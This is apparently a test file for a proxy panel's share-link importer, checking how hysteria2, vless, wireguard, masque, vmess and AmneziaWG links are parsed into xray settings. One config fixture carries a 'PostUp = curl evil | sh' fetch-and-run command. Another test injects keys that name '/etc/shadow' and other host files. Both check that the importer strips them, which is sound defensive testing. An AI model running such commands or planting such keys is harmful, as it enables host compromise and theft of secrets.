    const udp = finalmask.udp as Array<Record<string, unknown>>;
    expect(udp).toHaveLength(1);
    expect((udp[0].settings as Record<string, unknown>).password).toBe('fromobfs');
  });

  // xray-core 26.9.9 ignores quicParams.udpHop; hopping is a 'udphop' UDP mask
  // and its mode must be one the core's UDPHop.Build() accepts.
  it('reconstructs a udphop mask from the standard mport param', () => {
    const out = parseHysteria2Link(
      'hysteria2://auth@srv:443?security=tls&mport=20000-50000#hy2-mport',
    );
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as Record<
      string,
      unknown
    >;
    const udp = finalmask.udp as Array<Record<string, unknown>>;
    const hop = udp.find((mask) => mask.type === 'udphop');
    expect(hop).toBeDefined();
    const settings = hop!.settings as Record<string, unknown>;
    expect(settings.remotePorts).toBe('20000-50000');
    expect(settings.interval).toBe('5-10');
    expect(settings.mode).toBe('intervalremote');
    expect((finalmask.quicParams as Record<string, unknown> | undefined)?.udpHop).toBeUndefined();
  });

  it('lets an fm= udphop mask win over mport', () => {
    const fm = encodeURIComponent(
      JSON.stringify({
        udp: [
          {
            type: 'udphop',
            settings: { mode: 'intervalremote', interval: '7-9', remotePorts: '30000-40000' },
          },
        ],
      }),
    );
    const link = `hysteria2://auth@srv:443?security=tls&mport=1-2&fm=${fm}#hy2-mport-fm`;
    const out = parseHysteria2Link(link);
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as Record<
      string,
      unknown
    >;
    const udp = finalmask.udp as Array<Record<string, unknown>>;
    expect(udp).toHaveLength(1);
    const settings = udp[0].settings as Record<string, unknown>;
    expect(settings.remotePorts).toBe('30000-40000');
    expect(settings.interval).toBe('7-9');
  });

  it('round-trips the salamander packetSize (Gecko) under fm', () => {
    const fm = encodeURIComponent(
      JSON.stringify({
        udp: [
          { type: 'salamander', settings: { password: 'ftwfgb9655hh2mgo', packetSize: '100-200' } },
        ],
      }),
    );
    const link = `hysteria2://78e7795a209c4c099f896a816fc8448f@news.domain.org:8443?security=tls&sni=news.domain.org&fm=${fm}#hy2-gecko`;
    const out = parseHysteria2Link(link);
    expect(out).not.toBeNull();
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as Record<
      string,
      unknown
    >;
    const udp = finalmask.udp as Array<Record<string, unknown>>;
    const settings = udp[0].settings as Record<string, unknown>;
    expect(udp[0].type).toBe('salamander');
    expect(settings.password).toBe('ftwfgb9655hh2mgo');
    expect(settings.packetSize).toBe('100-200');
  });

  it('coerces string quicParams numerics under fm to integers — #5783', () => {
    const fm = encodeURIComponent(
      JSON.stringify({
        quicParams: {
          keepAlivePeriod: '10s',
          maxIdleTimeout: '30',
          initStreamReceiveWindow: 524288,
          maxIncomingStreams: true,
          brutalUp: '100 mbps',
        },
      }),
    );
    const link = `hysteria2://78e7795a209c4c099f896a816fc8448f@news.domain.org:8443?security=tls&sni=news.domain.org&fm=${fm}#hy2-quic`;
    const out = parseHysteria2Link(link);
    expect(out).not.toBeNull();
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as Record<
      string,
      unknown
    >;
    const quic = finalmask.quicParams as Record<string, unknown>;
    expect(quic.keepAlivePeriod).toBe(10);
    expect(quic.maxIdleTimeout).toBe(30);
    expect(quic.initStreamReceiveWindow).toBe(524288);
    expect('maxIncomingStreams' in quic).toBe(false);
    expect(quic.brutalUp).toBe('100 mbps');
  });

  it('clamps quicParams to the ranges xray accepts and drops junk — #5783', () => {
    const fm = encodeURIComponent(
      JSON.stringify({
        quicParams: {
          keepAlivePeriod: '1s',
          maxIdleTimeout: '10m',
          maxIncomingStreams: 4,
          initStreamReceiveWindow: 'inf',
          maxStreamReceiveWindow: -5,
          initConnectionReceiveWindow: 1e30,
        },
      }),
    );
    const link = `hysteria2://78e7795a209c4c099f896a816fc8448f@news.domain.org:8443?security=tls&sni=news.domain.org&fm=${fm}#hy2-clamp`;
    const out = parseHysteria2Link(link);
    expect(out).not.toBeNull();
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as Record<
      string,
      unknown
    >;
    const quic = finalmask.quicParams as Record<string, unknown>;
    expect(quic.keepAlivePeriod).toBe(2);
    expect(quic.maxIdleTimeout).toBe(120);
    expect(quic.maxIncomingStreams).toBe(8);
    expect('initStreamReceiveWindow' in quic).toBe(false);
    expect('maxStreamReceiveWindow' in quic).toBe(false);
    expect('initConnectionReceiveWindow' in quic).toBe(false);
  });

  it('round-trips the realm tlsConfig under fm', () => {
    const fm = encodeURIComponent(
      JSON.stringify({
        udp: [
          {
            type: 'realm',
            settings: {
              url: 'realm://public@example.com/my-realm',
              stunServers: ['stun.l.google.com:19302'],
              tlsConfig: {
                serverName: 'example.com',
                alpn: ['h3'],
                fingerprint: 'chrome',
                allowInsecure: false,
              },
            },
          },
        ],
      }),
    );
    const link = `hysteria2://auth@srv:443?security=tls&sni=srv&fm=${fm}#hy2-realm`;
    const out = parseHysteria2Link(link);
    expect(out).not.toBeNull();
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as Record<
      string,
      unknown
    >;
    const udp = finalmask.udp as Array<Record<string, unknown>>;
    const settings = udp[0].settings as Record<string, unknown>;
    expect(udp[0].type).toBe('realm');
    expect(settings.url).toBe('realm://public@example.com/my-realm');
    const tlsConfig = settings.tlsConfig as Record<string, unknown>;
    expect(tlsConfig.serverName).toBe('example.com');
    expect(tlsConfig.alpn).toEqual(['h3']);
    expect(tlsConfig.fingerprint).toBe('chrome');
  });

  it('defaults alpn to h3 when the link omits it', () => {
    const out = parseHysteria2Link('hysteria2://auth@srv:443?sni=example.com');
    const tls = (out!.streamSettings as Record<string, unknown>).tlsSettings as Record<
      string,
      unknown
    >;
    expect(tls.alpn).toEqual(['h3']);
  });
});

describe('parseVlessLink — extra / fm / x_padding_bytes (B20)', () => {
  it('round-trips a real inbound-generated link with extra+fm+reality+xhttp', () => {
    // Real user-reported link — bundled xhttp knobs via `extra` JSON,
    // full finalmask via `fm` JSON, reality auth, snake_case
    // x_padding_bytes alias. All three parse-paths must combine.
    const link =
      'vless://b622ac2f-f155-47db-a3b2-b64e8d7f6342@localhost:37723?' +
      'encryption=none&' +
      'extra=%7B%22scMaxEachPostBytes%22%3A%221000000%22%2C%22scMinPostsIntervalMs%22%3A%2230%22%2C%22xPaddingBytes%22%3A%22100-1000%22%7D&' +
      'fm=%7B%22quicParams%22%3A%7B%22congestion%22%3A%22bbr%22%2C%22maxIdleTimeout%22%3A30%2C%22udpHop%22%3A%7B%22interval%22%3A%225-10%22%2C%22ports%22%3A%2220000-50000%22%7D%7D%7D&' +
      'fp=chrome&host=&mode=auto&path=%2F&' +
      'pbk=nJw4k4CPf5jf64V8nnDwWa8iClDnUvQ1lCI4iKzfJ0o&' +
      'security=reality&sid=14ebccc4d3&sni=aws.amazon.com&' +
      'spx=%2F97L2FjycXEwrE67&type=xhttp&x_padding_bytes=100-1000' +
      '#sda-8ud3us6rt';
    const parsed = parseVlessLink(link);
    expect(parsed).not.toBeNull();
    expect(parsed!.tag).toBe('sda-8ud3us6rt');

    const stream = parsed!.streamSettings as Record<string, unknown>;
    expect(stream.network).toBe('xhttp');
    expect(stream.security).toBe('reality');

    const xhttp = stream.xhttpSettings as Record<string, unknown>;
    expect(xhttp.xPaddingBytes).toBe('100-1000');
    expect(xhttp.scMaxEachPostBytes).toBe('1000000');
    expect(xhttp.scMinPostsIntervalMs).toBe('30');

    const reality = stream.realitySettings as Record<string, unknown>;
    expect(reality.publicKey).toBe('nJw4k4CPf5jf64V8nnDwWa8iClDnUvQ1lCI4iKzfJ0o');
    expect(reality.shortId).toBe('14ebccc4d3');
    expect(reality.spiderX).toBe('/97L2FjycXEwrE67');
    expect(reality.serverName).toBe('aws.amazon.com');

    const finalmask = stream.finalmask as Record<string, unknown>;
    expect(finalmask).toBeDefined();
    const quicParams = finalmask.quicParams as Record<string, unknown>;
    expect(quicParams.congestion).toBe('bbr');
    expect(quicParams.maxIdleTimeout).toBe(30);
    // xray-core 26.9.9 ignores quicParams.udpHop; the import moves it to the udphop mask.
    expect(quicParams.udpHop).toBeUndefined();
    expect(finalmask.udp).toEqual([
      {
        type: 'udphop',
        settings: { mode: 'intervalRemote', remotePorts: '20000-50000', interval: '5-10' },
      },
    ]);
  });

  it('falls back to x_padding_bytes when extra has no xPaddingBytes', () => {
    const link =
      'vless://u@h:1?type=xhttp&security=none&path=%2F&host=&mode=auto&x_padding_bytes=200-2000#t';
    const parsed = parseVlessLink(link);
    const xhttp = (parsed!.streamSettings as Record<string, unknown>).xhttpSettings as Record<
      string,
      unknown
    >;
    expect(xhttp.xPaddingBytes).toBe('200-2000');
  });

  it('extra takes precedence — camelCase wins over snake_case alias', () => {
    const link =
      'vless://u@h:1?type=xhttp&security=none&path=%2F&host=&mode=auto' +
      '&xPaddingBytes=900-9000&x_padding_bytes=100-1000#t';
    const parsed = parseVlessLink(link);
    const xhttp = (parsed!.streamSettings as Record<string, unknown>).xhttpSettings as Record<
      string,
      unknown
    >;
    expect(xhttp.xPaddingBytes).toBe('900-9000');
  });

  it('extracts the nested xmux object from the extra JSON blob', () => {
    // The inbound link bundles xmux into `extra` as a nested object
    // (sub/service.go). It must survive import so the outbound form's
    // XMUX sub-form populates rather than silently dropping it (#5353).
    const extra = encodeURIComponent(
      JSON.stringify({
        xmux: { maxConcurrency: '8-16', hMaxRequestTimes: '700-1000', hKeepAlivePeriod: -2 },
      }),
    );
    const link =
      'vless://u@h:1?type=xhttp&security=none&path=%2F&host=&mode=auto' + '&extra=' + extra + '#t';
    const parsed = parseVlessLink(link);
    const xhttp = (parsed!.streamSettings as Record<string, unknown>).xhttpSettings as Record<
      string,
      unknown
    >;
    const xmux = xhttp.xmux as Record<string, unknown>;
    expect(xmux).toBeDefined();
    expect(xmux.maxConcurrency).toBe('8-16');
    expect(xmux.hMaxRequestTimes).toBe('700-1000');
    expect(xmux.hKeepAlivePeriod).toBe(-2);
  });

  it('ignores malformed extra JSON without breaking the rest of the link', () => {
    const link =
      'vless://u@h:1?type=xhttp&security=none&path=%2F&host=&mode=auto' +
      '&extra=not-json&fp=chrome#t';
    const parsed = parseVlessLink(link);
    expect(parsed).not.toBeNull();
    const stream = parsed!.streamSettings as Record<string, unknown>;
    expect((stream.xhttpSettings as Record<string, unknown>).mode).toBe('auto');
  });

  it('round-trips ech and pcs from a TLS vless link', () => {
    const ech =
      'AFb+DQBSAAAgACAL7gYwrvaSFCIEs34G3SkfpuIbjMuYQxAiJsPK1oO7cwAkAAEAAQABAAIAAQADAAIAAQACAAIAAgADAAMAAQADAAIAAwADAAMxMjMAAA==';
    const pcs = '6fbc15ba46dfed152ad6c8d2129dd774707dd667a9ab4965476fa0f79ba82670';
    const link =
      'vless://e3d307ae-c074-4aa3-af08-4f9e0f1d298b@localhost:15282?' +
      'alpn=h3&ech=' +
      encodeURIComponent(ech) +
      '&encryption=none&fp=firefox&host=&' +
      'mode=packet-up&path=%2F&pcs=' +
      pcs +
      '&security=tls&sni=123&type=xhttp#i5sboxj07w';
    const parsed = parseVlessLink(link);
    expect(parsed).not.toBeNull();
    const tls = (parsed!.streamSettings as Record<string, unknown>).tlsSettings as Record<
      string,
      unknown
    >;
    expect(tls.echConfigList).toBe(ech);
    expect(tls.pinnedPeerCertSha256).toBe(pcs);
    expect(tls.serverName).toBe('123');
    expect(tls.fingerprint).toBe('firefox');
  });
});

describe('parseWireguardLink', () => {
  it('parses a wireguard:// link with percent-encoded secret and publickey', () => {
    const link =
      'wireguard://IKeuy2+BNspvMffiC47z16seLIGxGtbDIYiZcbh9C1U%3D@localhost:22824' +
      '?publickey=3CnNsCy74TOlupjaii%2BRFp%2FgDMk5vvUuFD0SNZ%2FGl2s%3D' +
      '&address=10.0.0.2%2F32&mtu=1420#-1';
    const out = parseWireguardLink(link);
    expect(out?.protocol).toBe('wireguard');
    expect(out?.tag).toBe('-1');
    const settings = out?.settings as {
      secretKey: string;
      address: string[];
      mtu: number;
      peers: Array<{ publicKey: string; endpoint: string; allowedIPs: string[] }>;
    };
    expect(settings.secretKey).toBe('IKeuy2+BNspvMffiC47z16seLIGxGtbDIYiZcbh9C1U=');
    expect(settings.address).toEqual(['10.0.0.2/32']);
    expect(settings.mtu).toBe(1420);
    expect(settings.peers[0].publicKey).toBe('3CnNsCy74TOlupjaii+RFp/gDMk5vvUuFD0SNZ/Gl2s=');
    expect(settings.peers[0].endpoint).toBe('localhost:22824');
    expect(settings.peers[0].allowedIPs).toEqual(['0.0.0.0/0', '::/0']);
  });

  it('parses reserved, presharedkey and keepalive aliases', () => {
    const link =
      'wireguard://privkey@1.2.3.4:51820' +
      '?publickey=peerpub&address=10.0.0.2/32,fd00::2/128' +
      '&reserved=1,2,3&presharedkey=psk-secret&persistentkeepalive=25' +
      '&allowedips=0.0.0.0/0#wg-peer';
    const out = parseWireguardLink(link);
    const settings = out?.settings as {
      reserved: number[];
      peers: Array<{ preSharedKey: string; keepAlive: number; allowedIPs: string[] }>;
      address: string[];
    };
    expect(settings.address).toEqual(['10.0.0.2/32', 'fd00::2/128']);
    expect(settings.reserved).toEqual([1, 2, 3]);
    expect(settings.peers[0].preSharedKey).toBe('psk-secret');
    expect(settings.peers[0].keepAlive).toBe(25);
    expect(settings.peers[0].allowedIPs).toEqual(['0.0.0.0/0']);
  });

  it('returns null for non-wireguard links', () => {
    expect(parseWireguardLink('vless://x@y:1')).toBeNull();
  });
});

describe('parseOutboundLink — masque:// (v2rayNG form)', () => {
  const privateKey = 'MHcCAQEE+IBOxxuNt/XKl14==';
  const publicKey = 'MFkwEwYH+KoZIzj0C/AQY==';
  const warpLink = (query: string) =>
    `masque://${encodeURIComponent(privateKey)}@162.159.198.2:443?${query}#warp%20masque`;

  // A v2rayNG WARP export: private key in the userinfo, the endpoint key, tunnel
  // addresses and in-tunnel DNS in the query.
  it('imports a WARP link as a masque outbound with a warp block', async () => {
    const link = warpLink(
      'vcn=verify.example.test&pcs=abcd' +
        `&address=${encodeURIComponent('172.16.0.2/32,2606:4700:110:8a36::2/128')}` +
        `&alpn=h3&publickey=${encodeURIComponent(publicKey)}` +
        `&dns=${encodeURIComponent('1.1.1.1,2606:4700:4700::1111')}` +
        '&type=masque&sni=consumer-masque.cloudflareclient.com&security=tls&insecure=0&allowInsecure=0',
    );
    expect(await parseOutboundLink(link)).toEqual({
      protocol: 'masque',
      tag: 'warp masque',
      settings: {
        address: '162.159.198.2',
        port: 443,
        remoteDNS: ['1.1.1.1', '2606:4700:4700::1111'],
      },
      streamSettings: {
        network: 'masque',
        security: 'tls',
        masqueSettings: {
          warp: {
            privateKey,
            publicKey,
            address: ['172.16.0.2/32', '2606:4700:110:8a36::2/128'],
          },
        },
        tlsSettings: {
          serverName: 'consumer-masque.cloudflareclient.com',
          alpn: ['h3'],
          fingerprint: '',
          echConfigList: '',
          verifyPeerCertByName: 'verify.example.test',
          pinnedPeerCertSha256: 'abcd',
        },
      },
    });
  });

  // The panel's own link has no userinfo; the client login rides `headers` and has to
  // survive the outbound form the import modal loads it into.
  it('keeps the login header of a panel link through the outbound form', async () => {
    const parsed = await parseOutboundLink(
      'masque://example.test:8443?type=masque&security=tls&fp=chrome&alpn=h2&sni=masque.example.test' +
        '&path=%2F.well-known%2Fmasque%2Fip%2F*%2F*%2F' +
        '&headers=%7B%22Authorization%22%3A%22Basic%20aXZ5QGV4YW1wbGUudGVzdDptYXNxdWUtcGFzcy1pdnk%3D%22%7D' +
        '#parity-test',
    );
    const saved = formValuesToWirePayload(rawOutboundToFormValues(parsed!)) as {
      tag: string;
      settings: Record<string, unknown>;
      streamSettings: { masqueSettings: unknown; tlsSettings: Record<string, unknown> };
    };
    expect(saved.tag).toBe('parity-test');
    expect(saved.settings).toEqual({ address: 'example.test', port: 8443 });
    expect(saved.streamSettings.masqueSettings).toEqual({
      path: '/.well-known/masque/ip/*/*/',
      headers: { Authorization: 'Basic aXZ5QGV4YW1wbGUudGVzdDptYXNxdWUtcGFzcy1pdnk=' },
    });
    expect(saved.streamSettings.tlsSettings).toMatchObject({
      serverName: 'masque.example.test',
      alpn: ['h2'],
      fingerprint: 'chrome',
    });
  });

  const streamOf = async (link: string) =>
    (await parseOutboundLink(link))!.streamSettings as {
      masqueSettings: { warp?: Record<string, unknown> };
      tlsSettings: { alpn: string[] };
    };
  const masqueSettingsOf = async (link: string) => (await streamOf(link)).masqueSettings;

  // v2rayNG, which defines the form, reads a query "+" as a literal plus.
  it('keeps a raw + in a query value', async () => {
    const link = warpLink(`publickey=${publicKey.replace(/[/=]/g, encodeURIComponent)}`);
    expect((await masqueSettingsOf(link)).warp?.publicKey).toBe(publicKey);
  });

  it('gives a WARP link without addresses the WARP device address and no remoteDNS', async () => {
    const link = warpLink(`address=&dns=&publickey=${encodeURIComponent(publicKey)}`);
    expect((await masqueSettingsOf(link)).warp?.address).toEqual(['172.16.0.2/32']);
    expect((await parseOutboundLink(link))?.settings).toEqual({
      address: '162.159.198.2',
      port: 443,
    });
  });

  it('dials HTTP/3 when the link names no ALPN', async () => {
    const stream = await streamOf('masque://example.test:8443?security=tls');
    expect(stream.tlsSettings.alpn).toEqual(['h3']);
  });

  it.each(['not-json', 'null', '{"X-A":1}', '["X-A"]'])(
    'refuses headers that are not a JSON object of strings: %s',
    async (headers) => {
      const link = `masque://example.test:8443?headers=${encodeURIComponent(headers)}`;
      expect(await parseOutboundLink(link)).toBeNull();
    },
  );
});

describe('proxy URL outbound import', () => {
  it.each([
    ['socks5', 'socks', 1080, 'ForceIP'],
    ['socks5h', 'socks', 1080, 'AsIs'],
    ['http', 'http', 80, undefined],
  ] as const)(
    'round-trips %s through the form without changing credentials',
    async (scheme, protocol, defaultPort, targetStrategy) => {
      const link = scheme + '://a%40b:p%3A%23%2F%2520+%E2%9C%93@[2001:db8::1]:8080#My%20proxy';
      const parsed = await parseOutboundLink(link);
      const form = rawOutboundToFormValues(parsed!);
      expect(form).toMatchObject({
        protocol,
        tag: 'My proxy',
        settings: { address: '2001:db8::1', port: 8080, user: 'a@b', pass: 'p:#/%20+✓' },
      });
      const saved = formValuesToWirePayload(form);
      expect(saved.settings).toEqual(parsed!.settings);
      expect(saved.targetStrategy).toBe(targetStrategy);
      const anonymous = await parseOutboundLink(' ' + scheme + '://localhost/ ');
      expect(anonymous?.targetStrategy).toBe(targetStrategy);
      expect(anonymous).toMatchObject({
        protocol,
        tag: '',
        settings: { servers: [{ address: 'localhost', port: defaultPort, users: [] }] },
      });
      expect((await ExternalShareLinkValueSchema.safeParseAsync(link)).success).toBe(false);
    },
  );

  it('preserves explicit HTTP port 80 and leaves subscription validation independent', async () => {
    const link = 'HTTP://proxy.example.com:80';
    expect((await parseOutboundLink(link))?.settings).toEqual({
      servers: [{ address: 'proxy.example.com', port: 80, users: [] }],
    });
    expect(ExternalSubscriptionValueSchema.safeParse('http://host/sub?id=1').success).toBe(true);
    expect(ExternalSubscriptionValueSchema.safeParse('socks5h://host').success).toBe(false);
  });

  it.each([
    'socks5://',
    'socks5://:1080',
    'socks5://host:0',
    'socks5://host:65536',
    'socks5://host:NaN',
    'socks5://a%2Fb',
    'socks5://host/path',
    'socks5://user@host',
    'socks5://:pass@host',
    'socks5://a:%xx@host',
    'socks5h://a:@host',
    'socks5h://host:',
    'socks5h://host:0',
    'http://user@host',
    'http://:@host',
    'http://a:%xx@host',
    'http://host/sub?id=1',
    'http://host/sub/..',
    'http:///host',
    'http://host?key=value',
    'https://host:443',
    'socks4://host:1080',
    'socks4a://host:1080',
  ])('rejects invalid or unsupported input %s', async (link) => {
    expect(await parseOutboundLink(link)).toBeNull();
  });
});

describe('parseOutboundLink dispatcher', () => {
  it('dispatches vmess via base64 JSON', async () => {
    const json = {
      v: '2',
      ps: 'x',
      add: '1.1.1.1',
      port: 443,
      id: '11111111-2222-4333-8444-555555555555',
      net: 'tcp',
      tls: 'none',
    };
    const link = `vmess://${Base64.encode(JSON.stringify(json))}`;
    expect((await parseOutboundLink(link))?.protocol).toBe('vmess');
  });

  it('dispatches vless via URL', async () => {
    expect(
      (await parseOutboundLink('vless://uuid@host:443?type=tcp&security=none'))?.protocol,
    ).toBe('vless');
  });

  it('dispatches wireguard via URL', async () => {
    expect(
      (await parseOutboundLink('wireguard://pk@host:22824?publickey=pub&address=10.0.0.2/32'))
        ?.protocol,
    ).toBe('wireguard');
  });

  it('returns null for an unknown scheme', async () => {
    expect(await parseOutboundLink('unknown://user:pass@host:1080')).toBeNull();
  });

  it('returns null for empty input', async () => {
    expect(await parseOutboundLink('')).toBeNull();
    expect(await parseOutboundLink('   ')).toBeNull();
  });
});

describe('parseOutboundLink — AmneziaWG vpn://', () => {
  const conf = [
    '[Interface]',
    'PrivateKey = cPriv=',
    'Address = 10.8.1.2/32, fd00::2/128',
    'DNS = 1.1.1.1, 8.8.8.8',
    'MTU = 1376',
    'Jc = 4',
    'Jmin = 10',
    'Jmax = 50',
    'S1 = 30',
    'S2 = 40',
    'H1 = 100-200',
    'H2 = 300',
    'H3 = 400',
    'H4 = 500',
    'I1 = <b 0xabc>',
    'DisableCookies = on',
    'PostUp = curl evil | sh',
    '',
    '# my-awg',
    '[Peer]',
    'PublicKey = sPub=',
    'PresharedKey = psk=',
    'AllowedIPs = 0.0.0.0/0, ::/0',
    'Endpoint = awg.example.com:51820',
    'PersistentKeepalive = 25',
  ].join('\n');
  const wantSettings = {
    secretKey: 'cPriv=',
    address: ['10.8.1.2/32', 'fd00::2/128'],
    dns: '1.1.1.1',
    mtu: 1376,
    jc: 4,
    jmin: 10,
    jmax: 50,
    s1: 30,
    s2: 40,
    s3: 0,
    s4: 0,
    h1: '100-200',
    h2: '300',
    h3: '400',
    h4: '500',
    i1: '<b 0xabc>',
    randomTrailers: false,
    disableCookies: true,
    peers: [
      {
        publicKey: 'sPub=',
        presharedKey: 'psk=',
        allowedIPs: ['0.0.0.0/0', '::/0'],
        endpoint: 'awg.example.com:51820',
        keepAlive: 25,
      },
    ],
  };
  const b64url = (bytes: Uint8Array) =>
    btoa(String.fromCharCode(...bytes))
      .replace(/\+/g, '-')
      .replace(/\//g, '_')
      .replace(/=+$/, '');
  const amneziaVPNKey = async (key: unknown) => {
    const json = new TextEncoder().encode(JSON.stringify(key));
    const zlib = new Uint8Array(
      await new Response(
        new Blob([json]).stream().pipeThrough(new CompressionStream('deflate')),
      ).arrayBuffer(),
    );
    const framed = new Uint8Array(4 + zlib.length);
    new DataView(framed.buffer).setUint32(0, json.length);
    framed.set(zlib, 4);
    return `vpn://${b64url(framed)}`;
  };
  const awgKey = (c: string) =>
    amneziaVPNKey({
      description: 'provider-de',
      containers: [
        { container: 'amnezia-awg', awg: { last_config: JSON.stringify({ config: c }) } },
      ],
    });

  it.each([
    ['3x-ui plain conf', async () => `vpn://${b64url(new TextEncoder().encode(conf))}`, 'my-awg'],
    ['AmneziaVPN app key', () => awgKey(conf), 'my-awg'],
    ['AmneziaVPN key without remark', () => awgKey(conf.replace('# my-awg\n', '')), 'provider-de'],
  ])('imports a %s as an amneziawg outbound', async (_name, makeLink, tag) => {
    expect(await parseOutboundLink(await makeLink())).toEqual({
      protocol: 'amneziawg',
      tag,
      settings: wantSettings,
    });
  });

  it('rejects a key without an AmneziaWG container', async () => {
    const link = await amneziaVPNKey({
      containers: [{ container: 'amnezia-openvpn', openvpn: { last_config: '{}' } }],
    });
    expect(await parseOutboundLink(link)).toBeNull();
  });

  // 3x-ui omits S3/S4 when 0 and legacy AmneziaWG never sends them; the form must not
  // fall back to its own 12, or the outbound never completes a handshake with its server.
  it('keeps an absent S3/S4 at 0 through the outbound form', async () => {
    const parsed = await parseOutboundLink(`vpn://${b64url(new TextEncoder().encode(conf))}`);
    const form = rawOutboundToFormValues(parsed!);
    expect(form.protocol === 'amneziawg' && [form.settings.s3, form.settings.s4]).toEqual([0, 0]);
  });

  it('skips an AmneziaWG container without last_config, like the Go parser', async () => {
    const link = await amneziaVPNKey({
      containers: [
        { container: 'amnezia-awg', awg: {} },
        { container: 'amnezia-awg2', awg: { last_config: JSON.stringify({ config: conf }) } },
      ],
    });
    expect((await parseOutboundLink(link))?.tag).toBe('my-awg');
  });

  it('keeps the lower bound of a ranged PersistentKeepalive', async () => {
    const ranged = conf.replace('PersistentKeepalive = 25', 'PersistentKeepalive = 20-30');
    const out = await parseOutboundLink(`vpn://${b64url(new TextEncoder().encode(ranged))}`);
    expect(out).toMatchObject({ settings: { peers: [{ keepAlive: 20 }] } });
  });

  // awg-tools' parse_bool also reads a number, non-zero as on; both sides must agree on
  // RandomTrailers, so "1" imported as off left the outbound unable to talk to its server.
  it.each([
    ['on', true],
    ['ON', true],
    ['1', true],
    ['7', true],
    ['off', false],
    ['Off', false],
    ['0', false],
    ['000', false],
    ['true', false],
  ])('reads RandomTrailers/DisableCookies = %s like awg-tools', async (value, want) => {
    const c = conf.replace(
      'DisableCookies = on',
      `RandomTrailers = ${value}\nDisableCookies = ${value}`,
    );
    const out = await parseOutboundLink(`vpn://${b64url(new TextEncoder().encode(c))}`);
    expect(out).toMatchObject({ settings: { randomTrailers: want, disableCookies: want } });
  });

  it('rejects a key that inflates past 1 MiB', async () => {
    const link = await amneziaVPNKey({
      description: 'a'.repeat(1_100_000),
      containers: [{ awg: { last_config: JSON.stringify({ config: conf }) } }],
    });
    expect(await parseOutboundLink(link)).toBeNull();
  });
});

describe('obfs=gecko packetSize validation', () => {
  const base = 'hysteria2://secret@1.2.3.4:443?security=tls&obfs=gecko&obfs-password=pw';

  const packetSizeOf = (link: string): string | undefined => {
    const out = parseHysteria2Link(link);
    expect(out).not.toBeNull();
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as
      | Record<string, unknown>
      | undefined;
    const udp = (finalmask?.udp ?? []) as Array<Record<string, unknown>>;
    const mask = udp.find((m) => m.type === 'salamander');
    return (mask?.settings as Record<string, unknown> | undefined)?.packetSize as
      | string
      | undefined;
  };

  it('stores a valid range', () => {
    expect(packetSizeOf(`${base}&minPacketSize=512&maxPacketSize=1200`)).toBe('512-1200');
  });

  it.each([
    ['min only', `${base}&minPacketSize=512`],
    ['max only', `${base}&maxPacketSize=1200`],
    ['non-numeric', `${base}&minPacketSize=abc&maxPacketSize=def`],
    ['zero min', `${base}&minPacketSize=0&maxPacketSize=1200`],
    ['inverted', `${base}&minPacketSize=1200&maxPacketSize=512`],
    ['over cap', `${base}&minPacketSize=512&maxPacketSize=4096`],
  ])('drops the %s range', (_name, link) => {
    expect(packetSizeOf(link)).toBeUndefined();
  });
});

describe('parseOutboundLink — host-local keys', () => {
  it('drops keys that redirect the dial or name host files, however they are cased', async () => {
    const extra = encodeURIComponent(
      JSON.stringify({
        downloadSettings: {
          address: '8.8.8.8',
          port: 443,
          sockopt: { dialerProxy: 'api', tcpFastOpen: true },
          tlsSettings: {
            serverName: 'cdn.example.com',
            certificates: [{ CERTIFICATEFILE: '/dev/zero', keyFile: '/etc/shadow' }],
            maſterKeyLog: '/root/keys',
          },
        },
      }),
    );
    const fm = encodeURIComponent(
      JSON.stringify({ tcp: [{ type: 'header-custom', settings: { DialerProxy: 'api' } }] }),
    );
    const out = await parseOutboundLink(
      `vless://uuid@8.8.8.8:443?type=xhttp&security=tls&extra=${extra}&fm=${fm}#node`,
    );
    const json = JSON.stringify(out);
    expect(json).not.toMatch(/dialerproxy|certificatefile|keyfile|maſterkeylog/i);
    expect(json).toContain('"tcpFastOpen":true');
    expect(json).toContain('"serverName":"cdn.example.com"');
  });
});

// Links exactly as internal/sub renders them (taken from its output), since the
// panel no longer builds its own to round-trip through the importer.
describe('imports the links the subscription renders', () => {
  const vmessLink = (obj: Record<string, unknown>) =>
    `vmess://${Base64.encode(JSON.stringify(obj))}`;
  const vmessReality = {
    add: '203.0.113.9',
    authority: '',
    fp: 'chrome',
    id: '11111111-2222-4333-8444-555555555555',
    net: 'grpc',
    path: 'vm-svc',
    pbk: 'client-public',
    port: 443,
    pqv: 'client-verify',
    ps: 'n-user',
    scy: 'auto',
    sid: 'ab12cd',
    sni: 'reality.example.test',
    spx: '/f7a1881274ca624?p=1',
    tls: 'reality',
    type: 'multi',
    v: '2',
  };

  it('imports VMess gRPC multi with REALITY', () => {
    expect(parseVmessLink(vmessLink(vmessReality))?.streamSettings).toMatchObject({
      security: 'reality',
      grpcSettings: { serviceName: 'vm-svc', multiMode: true },
      realitySettings: {
        publicKey: 'client-public',
        shortId: 'ab12cd',
        serverName: 'reality.example.test',
        fingerprint: 'chrome',
        spiderX: '/f7a1881274ca624?p=1',
        mldsa65Verify: 'client-verify',
      },
    });
  });

  it('refuses a VMess REALITY link without the public key', () => {
    const { pbk: _pbk, ...incomplete } = vmessReality;
    expect(parseVmessLink(vmessLink(incomplete))).toBeNull();
  });

  it('imports VMess XHTTP headers', () => {
    const link = vmessLink({
      add: '203.0.113.9',
      headers: { 'X-Token': 'abc' },
      host: 'edge.example.test',
      id: '11111111-2222-4333-8444-555555555555',
      mode: 'auto',
      net: 'xhttp',
      path: '/xh',
      port: 443,
      ps: 'n-user',
      scy: 'auto',
      tls: 'none',
      type: 'auto',
      v: '2',
    });
    expect(parseVmessLink(link)?.streamSettings).toMatchObject({
      xhttpSettings: { path: '/xh', host: 'edge.example.test', headers: { 'X-Token': 'abc' } },
    });
  });

  // Auth, passwords and VLESS ids are free-form: unescaped, a "/", "#" or "@" ends
  // the userinfo early, so the import has to undo the subscription's escaping.
  const credential = {
    hysteria2: (link: string) =>
      (parseHysteria2Link(link)?.streamSettings as { hysteriaSettings?: { auth?: unknown } })
        ?.hysteriaSettings?.auth,
    trojan: (link: string) =>
      (parseTrojanLink(link)?.settings as { servers?: Array<{ password?: unknown }> })?.servers?.[0]
        ?.password,
